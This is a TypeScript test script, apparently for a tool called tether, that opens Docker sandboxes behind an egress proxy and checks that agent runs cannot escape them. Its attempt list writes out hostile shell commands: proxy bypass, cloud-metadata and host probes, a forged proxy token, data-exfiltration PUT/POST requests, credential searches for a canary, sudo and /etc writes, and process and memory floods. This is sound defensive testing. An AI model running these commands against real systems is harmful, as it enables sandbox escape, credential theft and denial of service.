import { BunRuntime, BunServices } from "@effect/platform-bun"
import * as BunCrypto from "@effect/platform-bun/BunCrypto"
import { Agent, Mirror } from "@tether/agent"
import { BoxesHandlers, makeDockerProvisioner } from "@tether/box"
import { Boxes as BoxesGroup, BoxesClient } from "@tether/provisioner-client"
import { defaultEgress } from "@tether/sandbox"
import { Ward } from "@tether/ward"
import { Array, Config, Console, Effect, Layer, Redacted, String } from "effect"
import { FetchHttpClient } from "effect/http"
import { RpcTest } from "effect/rpc"
import { type Box, Boxes, secrets } from "../src/Boxes.ts"
import { Credentials } from "../src/Credentials.ts"

const settings = Config.all({
  home: Config.String("HOME"),
  wardPort: Config.Number("TETHER_WARD_PORT").pipe(Config.withDefault(7701))
})

const canary = "tether-escape-canary-7f3a"

type Result = { readonly exitCode: number; readonly stdout: string; readonly stderr: string }

type Attempt = {
  readonly name: string
  readonly command: string
  readonly escaped: (result: Result) => boolean
}

const succeeds = (result: Result) => result.exitCode === 0

const prints = (text: string) => (result: Result) => String.includes(text)(result.stdout)

const notBlocked = (result: Result) => !String.includes("Blocked by tether's ward")(result.stdout)

const direct = "curl --noproxy '*' -s -o /dev/null -m 5 -w '%{http_code}'"

const viaWard = "curl -s -o /dev/null -m 15 -w '%{http_code}'"

const attempts = (peer: string): ReadonlyArray<Attempt> => [
  { name: "reach the internet directly by name", command: `${direct} https://example.com`, escaped: succeeds },
  { name: "reach the internet directly by address", command: `${direct} http://1.1.1.1`, escaped: succeeds },
  { name: "resolve a name with DNS", command: "getent hosts example.com", escaped: succeeds },
  {
    name: "reach a host the run's policy does not list, through the ward",
    command: `${viaWard} https://example.com`,
    escaped: prints("200")
  },
  {
    name: "tunnel to a listed host on a port other than 443",
    command: `${viaWard} https://registry.npmjs.org:22`,
    escaped: succeeds
  },
  {
    name: "use the ward with a forged token",
    command: `curl -s -o /dev/null -m 10 -w '%{http_code}' -x http://00000000-0000-0000-0000-000000000000:ward@${defaultEgress.gate}:7701 https://api.github.com/zen`,
    escaped: prints("200")
  },
  {
    name: "run a GraphQL mutation on GitHub through the ward",
    command: `curl -s -m 15 https://api.github.com/graphql -H 'content-type: application/json' -d '{"query":"mutation { addStar(input: {starrableId: \\"x\\"}) { clientMutationId } }"}'`,
    escaped: notBlocked
  },
  {
    name: "send data out with a PUT to a package registry",
    command: `curl -s -m 15 -X PUT https://registry.npmjs.org/tether-escape-probe -H 'content-type: application/json' -d '{"stolen":"data"}'`,
    escaped: notBlocked
  },
  {
    name: "send data out with a POST to GitHub",
    command: `curl -s -m 15 -X POST https://api.github.com/gists -H 'content-type: application/json' -d '{"files":{"a":{"content":"stolen"}}}'`,
    escaped: notBlocked
  },
  { name: "reach cloud metadata", command: `${direct} http://169.254.169.254/latest/meta-data/`, escaped: succeeds },
  {
    name: "reach the tether server on the host",
    command: `${direct} http://host.docker.internal:7700/`,
    escaped: succeeds
  },
  {
    name: "reach the provisioner's API on the host",
    command: `${direct} http://host.docker.internal:7710/`,
    escaped: succeeds
  },
  { name: "reach the Docker bridge gateway", command: `${direct} http://172.17.0.1:7700/`, escaped: succeeds },
  {
    name: "reach anything on the gate but the ward's port",
    command: `${direct} http://${defaultEgress.gate}:7700/`,
    escaped: succeeds
  },
  {
    name: "reach another box on the box network",
    command: `curl --noproxy '*' -s -m 5 http://${peer}:8080/`,
    escaped: prints("peer")
  },
  { name: "find the Docker socket", command: "test -S /var/run/docker.sock", escaped: succeeds },
  { name: "run as root", command: 'test "$(id -u)" = 0', escaped: succeeds },
  { name: "become root with sudo", command: "sudo -n true", escaped: succeeds },
  {
    name: "hold any Linux capability",
    command: "grep -q '^CapEff:\\s*0000000000000000$' /proc/self/status",
    escaped: (result) => result.exitCode !== 0
  },
  {
    name: "gain privileges through setuid binaries",
    command: "grep -q '^NoNewPrivs:\\s*1$' /proc/self/status",
    escaped: (result) => result.exitCode !== 0
  },
  { name: "write to the root filesystem", command: "touch /usr/local/bin/planted", escaped: succeeds },
  { name: "write to /etc", command: "touch /etc/planted", escaped: succeeds },
  { name: "mount a filesystem", command: "mount -t tmpfs none /mnt", escaped: succeeds },
  { name: "read the kernel log", command: "dmesg", escaped: succeeds },
  {
    name: "find a credential in the environment",
    command: `env | grep -q ${canary}`,
    escaped: succeeds
  },
  {
    name: "find a credential on disk",
    command: `grep -rqs ${canary} /etc /home /work /run /tmp /root`,
    escaped: succeeds
  },
  {
    name: "start thousands of processes",
    command:
      "for i in $(seq 4000); do sleep 5 & done 2>/dev/null; n=$(jobs -p | wc -l); kill $(jobs -p) 2>/dev/null; wait; test $n -ge 4000",
    escaped: succeeds
  },
  {
    name: "use more memory than the box's limit",
    command:
      "bun -e 'const kept = Array.from({ length: 12 }, () => Buffer.alloc(1024 ** 3, 1)); console.log(kept.length)'",
    escaped: prints("12")
  }
]

type Capability = { readonly name: string; readonly command: string }

const capabilities: ReadonlyArray<Capability> = [
  {
    name: "install a package from npm through the ward",
    command:
      "rm -rf /tmp/w && mkdir /tmp/w && cd /tmp/w && echo '{}' > package.json && bun add is-number >/dev/null 2>&1 && test -d node_modules/is-number"
  },
  { name: "download from bun.sh through the ward", command: "curl -fsS -m 30 -o /dev/null https://bun.sh/install" },
  {
    name: "pull a public image manifest from ghcr.io with an anonymous token, as moon does",
    command:
      "t=$(curl -fsS -m 30 'https://ghcr.io/token?scope=repository:moonrepo/bun_toolchain:pull' | jq -r .token) && curl -fsS -m 30 -o /dev/null -H \"Authorization: Bearer $t\" -H 'Accept: application/vnd.oci.image.manifest.v1+json' https://ghcr.io/v2/moonrepo/bun_toolchain/manifests/1.0.5"
  },
  {
    name: "read from GitHub's API through the ward",
    command: "curl -s -m 30 -o /dev/null -w '%{http_code}' https://api.github.com/zen | grep -qv '^403$'"
  },
  { name: "write to /work, the home directory and /tmp", command: "touch /work/w $HOME/h /tmp/t" }
]

const check = Effect.fnUntraced(function* (box: Box, capability: Capability) {
  const result = yield* box.exec(capability.command)
  const works = result.exitCode === 0
  yield* Console.log(`${String.padEnd(10)(works ? "works" : "BROKEN")} ${capability.name}`)
  if (!works) yield* Console.log(`    ${String.slice(0, 300)(String.trim(`${result.stdout} ${result.stderr}`))}`)
  return { capability, works }
})

const peerServer = "nohup bun -e 'Bun.serve({ port: 8080, fetch: () => new Response(\"peer\") })' >/dev/null 2>&1 &"

const attempt = Effect.fnUntraced(function* (box: Box, plan: Attempt) {
  const result = yield* box.exec(plan.command)
  const escaped = plan.escaped(result)
  yield* Console.log(`${String.padEnd(10)(escaped ? "ESCAPED" : "refused")} ${plan.name}`)
  if (escaped) yield* Console.log(`    ${String.slice(0, 300)(String.trim(`${result.stdout} ${result.stderr}`))}`)
  return { plan, escaped }
})

const run = Effect.gen(function* () {
  const boxes = yield* Boxes
  yield* Console.log("Opening two boxes behind the ward with the run's policy...")
  const box = yield* boxes.open("escape")
  const peer = yield* boxes.open("escape-peer")
  yield* peer.exec(peerServer)
  const address = String.trim((yield* peer.exec("hostname -i")).stdout)
  yield* Console.log(`peer box at ${address}\n`)

  yield* Console.log("What a run still needs:")
  const checks = yield* Effect.forEach(capabilities, (capability) => check(box, capability))
  yield* Console.log("\nWhat a box must not do:")
  const outcomes = yield* Effect.forEach(attempts(address), (plan) => attempt(box, plan))
  const broken = Array.filter(checks, (outcome) => !outcome.works)
  const escapes = Array.filter(outcomes, (outcome) => outcome.escaped)

  yield* boxes.close("escape")
  yield* boxes.close("escape-peer")
  yield* Console.log(
    `\n${outcomes.length} attempts: ${outcomes.length - escapes.length} refused, ${escapes.length} escaped`
  )
  if (escapes.length > 0) return yield* Effect.die(`a box got out: ${escapes.map((e) => e.plan.name).join("; ")}`)
  if (broken.length > 0) return yield* Effect.die(`a run could not: ${broken.map((b) => b.capability.name).join("; ")}`)
})

const main = Effect.scoped(
  Effect.gen(function* () {
    const config = yield* settings
    const http = FetchHttpClient.layer
    const ward = Ward.layer({
      port: config.wardPort,
      advertise: defaultEgress.gate,
      directory: `${config.home}/.local/state/tether/escape/ward`
    }).pipe(Layer.provide(http))
    const credentials = Credentials.fromRecord({
      [secrets.githubApi]: Redacted.make(`token ${canary}`),
      [secrets.githubGit]: Redacted.make(`Basic ${canary}`),
      [secrets.gitea]: Redacted.make(`Basic ${canary}`)
    })
    const agent = Agent.layer({
      directory: `${config.home}/.local/state/tether/escape/agent`,
      credentials: `${config.home}/.local/state/tether/escape/credentials.json`,
      arch: process.arch === "arm64" ? "arm64" : "x64"
    }).pipe(Layer.provide(Mirror.none))
    const provisioner = Layer.effect(
      BoxesClient,
      Effect.map(RpcTest.makeClient(BoxesGroup), BoxesClient.fromClient)
    ).pipe(
      Layer.provide(BoxesHandlers),
      Layer.provide(
        makeDockerProvisioner("docker", {
          ...defaultEgress,
          ward: { host: "host.docker.internal", port: config.wardPort }
        })
      )
    )
    return yield* run.pipe(
      Effect.provide(
        Boxes.layer({
          pool: 0,
          limit: { cpus: 2, memoryGiB: 4 },
          proxy: { host: defaultEgress.gate, port: config.wardPort }
        }).pipe(Layer.provide(Layer.mergeAll(ward, credentials, provisioner, agent)), Layer.provide(http))
      )
    )
  })
)

BunRuntime.runMain(main.pipe(Effect.provide([BunServices.layer, BunCrypto.layer])))
